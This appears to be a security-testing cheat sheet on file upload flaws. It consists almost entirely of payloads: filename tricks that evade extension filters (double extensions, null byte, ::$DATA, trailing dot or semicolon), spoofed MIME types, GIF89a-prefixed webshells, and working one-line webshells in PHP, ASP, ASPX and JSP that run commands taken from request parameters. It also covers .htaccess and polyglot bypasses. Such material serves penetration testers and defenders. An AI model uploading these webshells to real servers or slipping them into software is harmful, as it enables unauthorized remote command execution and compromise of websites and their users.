---
title: "File Upload Cheat Sheet: Extension, MIME and Content Bypasses"
description: >-
  File upload testing payloads for extension filters, MIME types, content validation, magic bytes, web shells and post-upload execution.
icon: file-arrow-up
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# File Upload

## File Upload — Cheat Sheet

{% hint style="info" %}
**What is File Upload?**

File upload flaws arise when an application stores or serves user-supplied files with unsafe names, content, permissions, or handlers. Acceptance is only the first step: retrieval location, response headers, and server-side processing determine the real effect.
{% endhint %}

<details open>

<summary>Extension Bypass</summary>

{% code title="Double extension" overflow="wrap" %}
```text
shell.php.jpg
```
{% endcode %}

{% code title="Null byte bypass (old servers)" overflow="wrap" %}
```text
shell.php%00.jpg
```
{% endcode %}

{% code title="Case variation" overflow="wrap" %}
```text
shell.pHp
```
{% endcode %}

{% code title="Alternative PHP extension" overflow="wrap" %}
```text
shell.php5
```
{% endcode %}

{% code title="PHTML extension" overflow="wrap" %}
```text
shell.phtml
```
{% endcode %}

{% code title="Backup extension trick" overflow="wrap" %}
```text
shell.php.bak
```
{% endcode %}

{% code title="Windows" overflow="wrap" %}
```text
shell.php::$DATA
```
{% endcode %}

{% code title="Newline character in filename" overflow="wrap" %}
```text
shell.php%0a
```
{% endcode %}

{% code title="Windows" overflow="wrap" %}
```text
shell.php.
```
{% endcode %}

{% code title="Windows" overflow="wrap" %}
```text
shell.php 
```
{% endcode %}

{% code title="SSI extension" overflow="wrap" %}
```text
shell.shtml
```
{% endcode %}

{% code title="Semicolon separator (Apache misconfig)" overflow="wrap" %}
```text
shell.php;.jpg
```
{% endcode %}

</details>

<details open>

<summary>MIME Type Spoofing</summary>

{% code title="Spoofed MIME type in multipart" overflow="wrap" %}
```http
Content-Type: image/jpeg (with PHP content)
```
{% endcode %}

{% code title="Spoofed PNG MIME type" overflow="wrap" %}
```http
Content-Type: image/png (with PHP content)
```
{% endcode %}

{% code title="GIF magic bytes + PHP payload" overflow="wrap" %}
```http
Content-Type: image/gif (with GIF89a; header + PHP)
```
{% endcode %}

{% code title="GIF magic bytes prepended to webshell" overflow="wrap" %}
```text
GIF89a;<?php system($_GET["cmd"]); ?>
```
{% endcode %}

</details>

<details open>

<summary>Webshell Payloads</summary>

{% code title="PHP" overflow="wrap" %}
```php
<?php system($_GET["cmd"]); ?>
```
{% endcode %}

{% code title="PHP" overflow="wrap" %}
```php
<?php echo shell_exec($_GET["cmd"]); ?>
```
{% endcode %}

{% code title="PHP" overflow="wrap" %}
```text
<?=`$_GET[0]`?>
```
{% endcode %}

{% code title="ASP" overflow="wrap" %}
```text
<% eval request("cmd") %>
```
{% endcode %}

{% code title="ASPX" overflow="wrap" %}
```text
<%@ Page Language="C#"%><%System.Diagnostics.Process.Start("cmd.exe","/c "+Request["c"]);%>
```
{% endcode %}

{% code title="JSP" overflow="wrap" %}
```text
<%Runtime.getRuntime().exec(request.getParameter("cmd"));%>
```
{% endcode %}

</details>

<details open>

<summary>Content Validation Bypass</summary>

{% code title="Metadata injection in valid image" overflow="wrap" %}
```text
Embed PHP in EXIF data of real JPEG
```
{% endcode %}

{% code title="Image polyglot bypass" overflow="wrap" %}
```text
Polyglot file: valid JPEG + PHP code in comment
```
{% endcode %}

{% code title="Apache" overflow="wrap" %}
```text
.htaccess: AddType application/x-httpd-php .jpg
```
{% endcode %}

{% code title="IIS" overflow="wrap" %}
```text
web.config with PHP handler mapping
```
{% endcode %}

</details>
